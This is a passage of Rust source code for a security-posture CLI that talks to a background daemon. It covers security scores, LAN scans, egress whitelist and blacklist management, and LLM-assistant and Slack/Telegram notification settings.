                .and_then(|(_, rest)| rest.split_once(')'))
                .map(|(field, _)| field);
            match field {
                None | Some("headers/signature") => ReportAnswer::Retry,
                Some(_) => ReportAnswer::Refused,
            }
        }
        _ => ReportAnswer::Refused,
    }
}

pub fn background_wait_for_connection(timeout: u64) -> i32 {
    // Display device and system info
    background_get_device_info();
    base_get_system_info();

    println!("Waiting for score computation and reporting to complete...");
    let mut timeout = timeout;

    let mut connection_status = ConnectionStatusAPI {
        connected_domain: "".to_string(),
        connected_user: "".to_string(),
        pin: "".to_string(),
        is_success: false,
        is_connected: false,
        is_success_pin: false,
        is_outdated_backend: false,
        is_outdated_threats: false,
        last_network_activity: "".to_string(),
        last_report_time: "".to_string(),
        last_report_signature: "".to_string(),
        backend_error_code: "".to_string(),
        backend_error_reason: "".to_string(),
        is_online: false,
    };

    // Wait until the daemon reports that it is connected, or until we time out.
    //
    // Once connected, the daemon can surface Hub-side errors on the report path
    // that pass by themselves (`report_answer`): they are retried within the
    // timeout. Any other ends the wait at once with the Hub's reason.
    while timeout > 0 {
        sleep(Duration::from_secs(5));
        timeout = timeout.saturating_sub(5);

        connection_status = match rpc_get_connection(
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(status) => status,
            Err(e) => {
                eprintln!("{}", connection_status_error(&e));
                return ERROR_CODE_SERVER_ERROR;
            }
        };

        // The backend error code won't reflect an actual error until communication
        // with the backend occurs, i.e. the connection is established.
        if connection_status.is_connected {
            match report_answer(
                &connection_status.backend_error_code,
                &connection_status.backend_error_reason,
            ) {
                ReportAnswer::Accepted => break,
                ReportAnswer::Retry => {
                    eprintln!(
                        "[WARN] Transient backend error while reporting (retrying, {}s left): {}, {}",
                        timeout,
                        connection_status.backend_error_code,
                        connection_status.backend_error_reason
                    );
                    continue;
                }
                ReportAnswer::Refused => {}
            }

            eprintln!(
                "Error attempting to connect to domain: {}, {}",
                connection_status.backend_error_code, connection_status.backend_error_reason
            );
            return ERROR_CODE_PARAM;
        }

        println!(
            "Waiting for score computation and reporting to complete... (connected: {}, network activity: {}, report signature: {})",
            connection_status.is_connected,
            connection_status.last_network_activity,
            connection_status.last_report_signature
        );
    }

    if timeout == 0 || !connection_status.is_connected {
        eprintln!("Timeout waiting for background process to connect to domain...");
        return ERROR_CODE_TIMEOUT;
    } else {
        println!(
            "Connection successful with domain {} and user {} (connected: {}, network activity: {})",
            connection_status.connected_domain,
            connection_status.connected_user,
            connection_status.is_connected,
            connection_status.last_network_activity
        );

        // Print the score results
        let score = match rpc_get_score(
            false,
            false,
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(score) => score,
            Err(e) => {
                eprintln!("Error getting score: {}", e);
                return ERROR_CODE_SERVER_ERROR;
            }
        };
        let url = get_threats_url().to_string();
        // Pretty print the final score with important details
        println!("Security Score summary:");
        println!("{}", score);
        println!("Model URL: {}", url);

        // Print the lanscan results
        let devices = match rpc_get_lanscan(
            false,
            false,
            false,
            &EDAMAME_CA_PEM,
            &EDAMAME_CLIENT_PEM,
            &EDAMAME_CLIENT_KEY,
            &EDAMAME_TARGET,
        ) {
            Ok(devices) => devices,
            Err(e) => {
                eprintln!("Error getting LAN devices: {}", e);
                return ERROR_CODE_SERVER_ERROR;
            }
        };
        println!("LAN scan completed at: {}", devices.last_scan);
        println!("{}", devices);
    }
    0
}

pub fn background_stop() -> i32 {
    match rpc_terminate(
        true,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(_) => (),
        Err(e) => {
            eprintln!("Error terminating background process: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    }
    0
}

pub fn background_get_history() -> i32 {
    match rpc_get_history(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(history) => {
            println!("History: {:#?}", history);
            0
        }
        Err(e) => {
            eprintln!("Error getting history: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    }
}

pub fn background_create_custom_whitelists_with_list() -> (String, i32) {
    match rpc_create_custom_whitelists(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(whitelists) => {
            if whitelists.is_empty() {
                eprintln!("Failed to create custom whitelists");
                return (String::new(), ERROR_CODE_SERVER_ERROR);
            } else {
                // The whitelist is a String represent a JSON object
                // We need to parse it and print it pretty
                let json_value: serde_json::Value = match serde_json::from_str(&whitelists) {
                    Ok(value) => value,
                    Err(e) => {
                        eprintln!("Error parsing whitelist JSON: {}", e);
                        return (String::new(), ERROR_CODE_SERVER_ERROR);
                    }
                };
                let pretty_json = match serde_json::to_string_pretty(&json_value) {
                    Ok(json) => json,
                    Err(e) => {
                        eprintln!("Error formatting whitelist JSON: {}", e);
                        return (String::new(), ERROR_CODE_SERVER_ERROR);
                    }
                };
                println!("{}", pretty_json);
                return (pretty_json, 0);
            }
        }
        Err(e) => {
            eprintln!("Error creating custom whitelists: {}", e);
            return (String::new(), ERROR_CODE_SERVER_ERROR);
        }
    }
}

pub fn background_create_custom_whitelists() -> i32 {
    let (_, exit_code) = background_create_custom_whitelists_with_list();
    exit_code
}

/// Create custom whitelists with process information included.
/// This provides stricter matching (connections must come from the same process).
pub fn background_create_custom_whitelists_with_process() -> i32 {
    match rpc_create_custom_whitelists_with_process(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(whitelists) => {
            if whitelists.is_empty() {
                eprintln!("Failed to create custom whitelists with process");
                return ERROR_CODE_SERVER_ERROR;
            } else {
                let json_value: serde_json::Value = match serde_json::from_str(&whitelists) {
                    Ok(value) => value,
                    Err(e) => {
                        eprintln!("Error parsing whitelist JSON: {}", e);
                        return ERROR_CODE_SERVER_ERROR;
                    }
                };
                let pretty_json = match serde_json::to_string_pretty(&json_value) {
                    Ok(json) => json,
                    Err(e) => {
                        eprintln!("Error formatting whitelist JSON: {}", e);
                        return ERROR_CODE_SERVER_ERROR;
                    }
                };
                println!("{}", pretty_json);
                return 0;
            }
        }
        Err(e) => {
            eprintln!("Error creating custom whitelists with process: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    }
}

/// Load a custom whitelist into the daemon. Exits non-zero when it is not
/// loaded: the JSON is checked here first (a malformed file, an unknown
/// field, no `custom_whitelist`, an undefined `extends` parent), then the
/// daemon's answer is read.
pub fn background_set_custom_whitelists(whitelist_json: String) -> i32 {
    if !whitelist_json.is_empty() {
        if let Err(e) = flodbadd::whitelists::parse_custom_whitelists(&whitelist_json) {
            eprintln!("Error setting custom whitelists: {:#}", e);
            return ERROR_CODE_PARAM;
        }
    }
    match rpc_set_custom_whitelists(
        whitelist_json.clone(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(answer) => match whitelist_envelope(&answer) {
            Ok(_) => 0,
            Err(e) => {
                eprintln!("Error setting custom whitelists: {}", e);
                ERROR_CODE_PARAM
            }
        },
        Err(e) if is_legacy_unit_answer(&e) => {
            // An older daemon reports nothing: check what it enforces now.
            let expected = if whitelist_json.is_empty() {
                ""
            } else {
                flodbadd::whitelists::CUSTOM_WHITELIST_NAME
            };
            match rpc_get_whitelist_name(
                &EDAMAME_CA_PEM,
                &EDAMAME_CLIENT_PEM,
                &EDAMAME_CLIENT_KEY,
                &EDAMAME_TARGET,
            ) {
                Ok(name) if name == expected => 0,
                Ok(name) => {
                    eprintln!(
                        "Error setting custom whitelists: the daemon enforces '{}' instead of '{}'",
                        name, expected
                    );
                    ERROR_CODE_SERVER_ERROR
                }
                Err(e) => {
                    eprintln!("Error checking the daemon's whitelist: {}", e);
                    ERROR_CODE_SERVER_ERROR
                }
            }
        }
        Err(e) => {
            eprintln!("Error setting custom whitelists: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Enforce a named whitelist. An unknown name exits 3: the daemon enforces it
/// as an empty list (every egress session non-conforming) and says which
/// names exist.
pub fn background_set_whitelist(whitelist_name: String) -> i32 {
    match rpc_set_whitelist(
        whitelist_name.clone(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(answer) => match whitelist_envelope(&answer) {
            Ok(_) => {
                if whitelist_name.is_empty() {
                    println!("Whitelist checks are off");
                } else {
                    println!("Whitelist '{}' is enforced", whitelist_name);
                }
                0
            }
            Err(e) => {
                eprintln!("Error setting whitelist '{}': {}", whitelist_name, e);
                ERROR_CODE_PARAM
            }
        },
        Err(e) if is_legacy_unit_answer(&e) => {
            eprintln!(
                "The daemon predates set-whitelist results (edamame_posture < 2.0.3); check it with get-whitelist-name"
            );
            ERROR_CODE_SERVER_ERROR
        }
        Err(e) => {
            eprintln!("Error setting whitelist '{}': {}", whitelist_name, e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Check the observed egress sessions (active since `since`, when given)
/// against the custom whitelist in `whitelist_json`, not the one the daemon
/// has loaded. Exit 0: all conform; 1: some do not; 2: nothing could be
/// checked; 3: the whitelist does not load. With `json_output`, the daemon's
/// JSON answer is printed as it is (on every exit code).
pub fn background_evaluate_custom_whitelists(
    whitelist_json: String,
    since: String,
    json_output: bool,
) -> i32 {
    if let Err(e) = flodbadd::whitelists::parse_custom_whitelists(&whitelist_json) {
        let error = format!("{:#}", e);
        if json_output {
            println!("{}", serde_json::json!({"success": false, "error": error}));
        }
        eprintln!("Error loading the whitelist: {}", error);
        return ERROR_CODE_PARAM;
    }
    let answer = match rpc_evaluate_custom_whitelists(
        whitelist_json,
        since,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(answer) => answer,
        Err(e) => {
            let error = format!("the daemon did not check the traffic: {}", e);
            if json_output {
                println!("{}", serde_json::json!({"success": false, "error": error}));
            }
            eprintln!("Error: {}", error);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    if json_output {
        println!("{}", answer);
    }
    let result = match whitelist_envelope(&answer) {
        Ok(result) => result,
        Err(e) => {
            eprintln!("The traffic could not be checked: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    let evaluated = result
        .get("evaluated")
        .and_then(|v| v.as_u64())
        .unwrap_or(0);
    let non_conforming = result
        .get("non_conforming")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    if !json_output {
        for session in &non_conforming {
            println!(
                "{} {}:{} -> {}:{} {} process={} AS{} {}: {}",
                session["protocol"].as_str().unwrap_or("?"),
                session["src_ip"].as_str().unwrap_or("?"),
                session["src_port"],
                session["dst_ip"].as_str().unwrap_or("?"),
                session["dst_port"],
                session["dst_domain"].as_str().unwrap_or("(no name)"),
                session["process"].as_str().unwrap_or("?"),
                session["as_number"],
                session["as_owner"].as_str().unwrap_or(""),
                session["reason"].as_str().unwrap_or(""),
            );
        }
    }
    eprintln!(
        "{} egress session(s) checked, {} not in the whitelist",
        evaluated,
        non_conforming.len()
    );
    // How the destination names of the sessions matched by name were
    // measured (daemons that report it); it does not change the exit code.
    if let Some(name_matches) = result.get("name_matches").filter(|v| v.is_object()) {
        let count = |key: &str| name_matches.get(key).and_then(|v| v.as_u64()).unwrap_or(0);
        eprintln!(
            "{} matched by destination name: {} with an observed DNS answer for their address by their first packet; {} whose name is their address's reverse name with a forward lookup returning the address, {} with one finding no such name, {} with one finding no address of that family, {} with one returning other addresses only; {} with observed answers for other addresses only, {} with no observed answer, {} not measured",
            count("matched"),
            count("answered"),
            count("reverse_confirmed"),
            count("refuted_no_such_name"),
            count("refuted_no_records"),
            count("refuted_other_addresses"),
            count("not_this_name"),
            count("unobserved"),
            count("unmeasured")
        );
    }
    if non_conforming.is_empty() {
        0
    } else {
        ERROR_CODE_MISMATCH
    }
}

/// Print (JSON) the custom whitelist in `whitelist_json` plus an entry for
/// every observed egress session (active since `since`, when given) that does
/// not conform to it: `{"success", "whitelist", "added", "evaluated",
/// "non_conforming"}`. The file is the base, never the daemon's live
/// whitelist. Exit 2 when nothing could be observed, 3 when the file does not
/// load.
pub fn background_augment_custom_whitelists_from(whitelist_json: String, since: String) -> i32 {
    if let Err(e) = flodbadd::whitelists::parse_custom_whitelists(&whitelist_json) {
        let error = format!("{:#}", e);
        println!("{}", serde_json::json!({"success": false, "error": error}));
        eprintln!("Error loading the whitelist: {}", error);
        return ERROR_CODE_PARAM;
    }
    match rpc_augment_custom_whitelists_from(
        whitelist_json,
        since,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(answer) => {
            println!("{}", answer);
            match whitelist_envelope(&answer) {
                Ok(result) => {
                    eprintln!(
                        "{} egress session(s) checked, {} outside the whitelist, {} entr(y/ies) added",
                        result.get("evaluated").and_then(|v| v.as_u64()).unwrap_or(0),
                        result.get("non_conforming").and_then(|v| v.as_u64()).unwrap_or(0),
                        result
                            .get("added")
                            .and_then(|v| v.as_array())
                            .map_or(0, |added| added.len())
                    );
                    0
                }
                Err(e) => {
                    eprintln!("Nothing was learned: {}", e);
                    ERROR_CODE_SERVER_ERROR
                }
            }
        }
        Err(e) => {
            let error = format!("the daemon did not learn from the traffic: {}", e);
            println!("{}", serde_json::json!({"success": false, "error": error}));
            eprintln!("Error: {}", error);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_create_and_set_custom_whitelists() -> i32 {
    let (whitelist_json, exit_code) = background_create_custom_whitelists_with_list();
    if exit_code != 0 {
        return exit_code;
    }
    background_set_custom_whitelists(whitelist_json)
}

pub fn background_get_score() -> i32 {
    match rpc_get_score(
        false,
        false,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(score) => {
            println!("Security Score summary:");
            println!("{}", score);

            // Get threats URL
            match rpc_get_threats_url(
                &EDAMAME_CA_PEM,
                &EDAMAME_CLIENT_PEM,
                &EDAMAME_CLIENT_KEY,
                &EDAMAME_TARGET,
            ) {
                Ok(url) => println!("Model URL: {}", url),
                Err(_) => (), // Ignore error if we can't get the URL
            }
            0
        }
        Err(e) => {
            eprintln!("Error getting score: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// Function to display anomalous sessions
pub fn background_get_anomalous_sessions(zeek_format: bool) -> i32 {
    // Get anomalous sessions
    let anomalous_sessions = match rpc_get_anomalous_sessions(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(sessions) => sessions,
        Err(e) => {
            eprintln!("Error getting anomalous sessions: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };

    if anomalous_sessions.is_empty() {
        return 0;
    }

    // Format and display sessions
    let formatted_sessions = if zeek_format {
        format_sessions_zeek(anomalous_sessions)
    } else {
        format_sessions_log(anomalous_sessions)
    };
    for session in formatted_sessions.iter() {
        println!("{}", session);
    }

    return 0; // Always return 0 on success, even if sessions are found
}

// Function to display blacklisted sessions
pub fn background_get_blacklisted_sessions(zeek_format: bool) -> i32 {
    // Get blacklisted sessions
    let blacklisted_sessions = match rpc_get_blacklisted_sessions(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(sessions) => sessions,
        Err(e) => {
            eprintln!("Error getting blacklisted sessions: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };

    if blacklisted_sessions.is_empty() {
        return 0;
    }

    // Format and display sessions
    let formatted_sessions = if zeek_format {
        format_sessions_zeek(blacklisted_sessions)
    } else {
        format_sessions_log(blacklisted_sessions)
    };
    for session in formatted_sessions.iter() {
        println!("{}", session);
    }

    return 0; // Always return 0 on success, even if sessions are found
}

fn validate_custom_blacklists_json(blacklist_json: &str) -> Result<(), String> {
    // Empty JSON is a supported "reset to default" signal.
    if blacklist_json.trim().is_empty() {
        return Ok(());
    }

    // Parse the exact schema used by flodbadd, so we fail fast with a useful
    // error message instead of sending malformed payloads over RPC.
    serde_json::from_str::<BlacklistsJSON>(blacklist_json)
        .map(|_| ())
        .map_err(|e| format!("Invalid custom blacklist JSON (schema mismatch): {e}"))
}

pub fn background_set_custom_blacklists(blacklist_json: String) -> i32 {
    if let Err(msg) = validate_custom_blacklists_json(&blacklist_json) {
        eprintln!("Error setting custom blacklists: {msg}");
        return ERROR_CODE_PARAM;
    }

    match rpc_set_custom_blacklists(
        blacklist_json,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(answer) => match whitelist_envelope(&answer) {
            Ok(_) => {
                println!("Custom blacklists set successfully.");
                0
            }
            Err(e) => {
                eprintln!("Error setting custom blacklists: {}", e);
                ERROR_CODE_SERVER_ERROR
            }
        },
        // A daemon before 2.4.3 answers nothing. The lists were read above.
        Err(e) if is_legacy_unit_answer(&e) => {
            println!("Custom blacklists sent; this daemon does not say whether it took them.");
            0
        }
        Err(e) => {
            eprintln!("Error setting custom blacklists: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// Function to retrieve blacklists
pub fn background_get_blacklists() -> i32 {
    match rpc_get_blacklists(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(blacklists) => {
            // The list is a String represent a JSON object
            // We need to parse it and print it pretty
            let json_value: serde_json::Value = match serde_json::from_str(&blacklists) {
                Ok(value) => value,
                Err(e) => {
                    eprintln!("Error parsing blacklist JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            let pretty_json = match serde_json::to_string_pretty(&json_value) {
                Ok(json) => json,
                Err(e) => {
                    eprintln!("Error formatting blacklist JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            println!("{}", pretty_json);
            0
        }
        Err(e) => {
            eprintln!("Error getting blacklists: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// Function to retrieve whitelists
pub fn background_get_whitelists() -> i32 {
    match rpc_get_whitelists(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(whitelists) => {
            // The list is a String represent a JSON object
            // We need to parse it and print it pretty
            let json_value: serde_json::Value = match serde_json::from_str(&whitelists) {
                Ok(value) => value,
                Err(e) => {
                    eprintln!("Error parsing whitelist JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            let pretty_json = match serde_json::to_string_pretty(&json_value) {
                Ok(json) => json,
                Err(e) => {
                    eprintln!("Error formatting whitelist JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            println!("{}", pretty_json);
            0
        }
        Err(e) => {
            eprintln!("Error getting whitelists: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// Function to retrieve whitelist name
pub fn background_get_whitelist_name() -> i32 {
    match rpc_get_whitelist_name(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(name) => {
            println!("{}", name);
            0
        }
        Err(e) => {
            eprintln!("Error getting whitelist name: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// Function to augment custom whitelists from the background process
pub fn background_augment_custom_whitelists() -> i32 {
    match rpc_augment_custom_whitelists_info(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok((whitelist_json, percent_changed)) => {
            if whitelist_json.is_empty() {
                eprintln!("Failed to augment custom whitelists");
                return ERROR_CODE_SERVER_ERROR;
            }

            // Informational: report % of changes to stderr so stdout remains JSON-only
            eprintln!("Percent of changes: {:.2}", percent_changed);

            match serde_json::from_str::<serde_json::Value>(&whitelist_json) {
                Ok(json_value) => {
                    match serde_json::to_string_pretty(&json_value) {
                        Ok(pretty_json) => println!("{}", pretty_json),
                        Err(_) => println!("{}", whitelist_json),
                    }
                    0
                }
                Err(e) => {
                    eprintln!("Error parsing augmented whitelist JSON: {}", e);
                    ERROR_CODE_PARAM
                }
            }
        }
        Err(e) => {
            eprintln!("Error augmenting custom whitelists: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Configure notification channels for the EDAMAME Portal provider path.
/// The EDAMAME API key is already set; this merges Slack/Telegram one-way
/// notification fields into the existing config by calling
/// `agentic_set_llm_config` with `provider="internal"` (the merge logic in
/// `api_agentic.rs` preserves OAuth/API-key state for the internal provider).
fn configure_edamame_notifications() {
    use edamame_core::api::api_agentic::*;

    let slack_bot_token = std::env::var("EDAMAME_AGENTIC_SLACK_BOT_TOKEN")
        .or_else(|_| std::env::var("EDAMAME_AGENTIC_WEBHOOK_ACTIONS_TOKEN"))
        .unwrap_or_default();
    let slack_actions_channel =
        std::env::var("EDAMAME_AGENTIC_SLACK_ACTIONS_CHANNEL").unwrap_or_default();
    let slack_escalations_channel =
        std::env::var("EDAMAME_AGENTIC_SLACK_ESCALATIONS_CHANNEL").unwrap_or_default();

    let telegram_bot_token = std::env::var("EDAMAME_TELEGRAM_BOT_TOKEN").unwrap_or_default();
    let telegram_chat_id = std::env::var("EDAMAME_TELEGRAM_CHAT_ID").unwrap_or_default();

    if slack_bot_token.is_empty()
        && (!slack_actions_channel.is_empty() || !slack_escalations_channel.is_empty())
    {
        warn!("Slack notifications requested but EDAMAME_AGENTIC_SLACK_BOT_TOKEN is missing");
    }

    if !slack_actions_channel.is_empty() {
        info!(
            "AI Assistant Slack actions channel configured: {}",
            slack_actions_channel
        );
    }
    if !slack_escalations_channel.is_empty() {
        info!(
            "AI Assistant Slack escalations channel configured: {}",
            slack_escalations_channel
        );
    }
    if !telegram_bot_token.is_empty() && !telegram_chat_id.is_empty() {
        info!(
            "Telegram notifications configured (chat_id: {})",
            telegram_chat_id
        );
    }

    if !slack_bot_token.is_empty() || !telegram_bot_token.is_empty() {
        let slack_enabled = !slack_bot_token.is_empty();
        let telegram_enabled = !telegram_bot_token.is_empty();
        let export_to_portal = std::env::var("EDAMAME_EXPORT_TO_PORTAL")
            .map(|v| !v.is_empty() && v != "0" && v.to_lowercase() != "false")
            .unwrap_or(false);
        if agentic_set_llm_config(
            "internal".to_string(),
            String::new(),
            String::new(),
            String::new(),
            String::new(),
            slack_bot_token,
            slack_actions_channel,
            slack_escalations_channel,
            telegram_bot_token,
            telegram_chat_id,
            slack_enabled,
            telegram_enabled,
            export_to_portal,
        ) {
            info!("Notification channels configured");
        } else {
            warn!("Failed to configure notification channels");
        }
    }
}

/// Configure Telegram interactive (bidirectional) mode: inline buttons for
/// execute/undo/dismiss/restore actions directly from the Telegram chat.
/// Called after both the LLM provider and one-way notification channels are set.
fn configure_telegram_interactive() {
    use edamame_core::api::api_agentic::*;

    let enabled = std::env::var("EDAMAME_TELEGRAM_INTERACTIVE_ENABLED")
        .map(|v| v == "true" || v == "1")
        .unwrap_or(false);

    if !enabled {
        return;
    }

    let allowed_user_ids: Vec<i64> = std::env::var("EDAMAME_TELEGRAM_ALLOWED_USER_IDS")
        .unwrap_or_default()
        .split(',')
        .filter_map(|s| s.trim().parse::<i64>().ok())
        .collect();

    if allowed_user_ids.is_empty() {
        warn!("Telegram interactive mode enabled but EDAMAME_TELEGRAM_ALLOWED_USER_IDS is empty -- no users will be authorized");
    }

    if agentic_set_telegram_interactive_config(enabled, allowed_user_ids.clone()) {
        info!(
            "Telegram interactive mode enabled ({} authorized user(s))",
            allowed_user_ids.len()
        );
    } else {
        warn!("Failed to configure Telegram interactive mode");
    }
}

/// Configure agentic LLM provider for background process
#[allow(unused_variables)]
pub fn background_configure_agentic(provider: String) {
    use edamame_core::api::api_agentic::*;

    info!("Configuring AI Assistant provider: {}", provider);

    // Unified API key handling for all providers: the file
    // EDAMAME_LLM_API_KEY_FILE names, else EDAMAME_LLM_API_KEY (Bedrock and
    // Mistral also take their vendor's own variable). A file that is refused
    // is not replaced with another key.
    let mut api_key = match crate::llm_key::of_this_process() {
        Ok(key) => key.unwrap_or_default(),
        Err(e) => {
            warn!("AI Assistant provider '{}' not configured: {}", provider, e);
            return;
        }
    };
    if api_key.is_empty() {
        let vendor_key_env = match provider.as_str() {
            "bedrock" => Some(BEDROCK_KEY_ENV),
            "mistral" => Some(MISTRAL_KEY_ENV),
            _ => None,
        };
        if let Some(name) = vendor_key_env {
            api_key = std::env::var(name).unwrap_or_default();
        }
    }

    // Handle EDAMAME Portal LLM
    if provider == "edamame" {
        if api_key.is_empty() {
            // A configuration state the operator reads in the log (a CI job
            // or a daemon started without the key), not a fault of the
            // daemon: warn, so it does not reach Sentry as an error.
            warn!("EDAMAME_LLM_API_KEY environment variable is required for provider 'edamame'; get your API key at https://portal.edamame.tech/api-keys");
            return;
        }

        if !is_portal_key(&api_key) {
            warn!("EDAMAME Portal API key should start with 'edm_' or 'edak_' prefix");
        }

        // Set the EDAMAME API key for headless authentication
        if agentic_set_edamame_api_key(api_key) {
            info!("AI Assistant configured with EDAMAME Portal LLM");
            // Trigger device registration with the Portal by querying the subscription/plan
            // endpoint. This mirrors the app's init sequence (agenticGetSubscriptionStatus
            // after OAuth sign-in) and ensures the device_id is known to the Portal before
            // any agentic_analysis calls are made.
            let status = agentic_get_subscription_status();
            info!(
                "Portal subscription: plan={}, usage={}",
                status.plan_name, status.usage
            );
        } else {
            // Core refused it (a managed configuration, an organization key)
            // or could not keep it, and logged which: a state of the device.
            warn!("AI Assistant not configured: the EDAMAME API key was not taken (the line above says why)");
        }

        configure_edamame_notifications();
        configure_telegram_interactive();
        return;
    }

    // Handle BYOLLM providers (claude, openai, ollama, bedrock, mistral)
    let env = |name: &str| std::env::var(name).ok();
    let listed = match provider.as_str() {
        "bedrock" => Some(resolve_bedrock_connection(&api_key, env).map(ListedConnection::Bedrock)),
        "mistral" => Some(resolve_mistral_connection(&api_key, env).map(ListedConnection::Mistral)),
        _ => None,
    };
    let listed = match listed.transpose() {
        Ok(listed) => listed,
        Err(e) => {
            error!("{}", e);
            return;
        }
    };
    // A provider that lists its models was checked with the trimmed key: the
    // same key is saved, or one read with a trailing newline or carriage
    // return would pass the listing and fail every call.
    let api_key = saved_api_key(listed.as_ref(), api_key);
    let (model, base_url) = match &listed {
        Some(connection) => (
            connection.model().to_string(),
            connection.base_url().to_string(),
        ),
        None => (
            std::env::var("EDAMAME_LLM_MODEL").unwrap_or_else(|_| match provider.as_str() {
                "claude" => "claude-haiku-4-5-20251001".to_string(),
                // gpt-5-mini was shut down on 2026-12-11; OpenAI names
                // gpt-6.1-terra as its replacement.
                "openai" => "gpt-6.1-terra".to_string(),
                "ollama" => "llama4".to_string(),
                _ => String::new(),
            }),
            std::env::var("EDAMAME_LLM_BASE_URL").unwrap_or_default(),
        ),
    };
    let slack_bot_token = std::env::var("EDAMAME_AGENTIC_SLACK_BOT_TOKEN")
        .or_else(|_| std::env::var("EDAMAME_AGENTIC_WEBHOOK_ACTIONS_TOKEN"))
        .unwrap_or_default();
    let slack_actions_channel =
        std::env::var("EDAMAME_AGENTIC_SLACK_ACTIONS_CHANNEL").unwrap_or_default();
    let slack_escalations_channel =
        std::env::var("EDAMAME_AGENTIC_SLACK_ESCALATIONS_CHANNEL").unwrap_or_default();

    let telegram_bot_token = std::env::var("EDAMAME_TELEGRAM_BOT_TOKEN").unwrap_or_default();
    let telegram_chat_id = std::env::var("EDAMAME_TELEGRAM_CHAT_ID").unwrap_or_default();

    // MCP PSK not needed for background mode (no external AI clients)
    let mcp_psk = String::new();

    let slack_enabled = !slack_bot_token.is_empty();
    let telegram_enabled = !telegram_bot_token.is_empty();
    let export_to_portal = std::env::var("EDAMAME_EXPORT_TO_PORTAL")
        .map(|v| !v.is_empty() && v != "0" && v.to_lowercase() != "false")
        .unwrap_or(false);
    if agentic_set_llm_config(
        provider.clone(),
        api_key.clone(),
        model.clone(),
        base_url,
        mcp_psk,
        slack_bot_token,
        slack_actions_channel,
        slack_escalations_channel,
        telegram_bot_token,
        telegram_chat_id,
        slack_enabled,
        telegram_enabled,
        export_to_portal,
    ) {
        match &listed {
            Some(connection) => finish_listed_connection(connection),
            None => info!("AI Assistant configured: {} / {}", provider, model),
        }
    } else {
        error!("Failed to configure AI Assistant. Check EDAMAME_LLM_API_KEY environment variable.");
    }

    configure_telegram_interactive();
}

/// AWS's own variable for a Bedrock API key, read when EDAMAME_LLM_API_KEY
/// is empty.
const BEDROCK_KEY_ENV: &str = "AWS_BEARER_TOKEN_BEDROCK";

/// Where the region of a Bedrock API key is read, in order: the key works in
/// the region it was created in only.
const BEDROCK_REGION_ENVS: &[&str] = &["EDAMAME_LLM_REGION", "AWS_REGION", "AWS_DEFAULT_REGION"];

/// The Bedrock model a daemon connects to, as `background_configure_agentic`
/// saves it.
#[derive(Debug, Clone, PartialEq)]
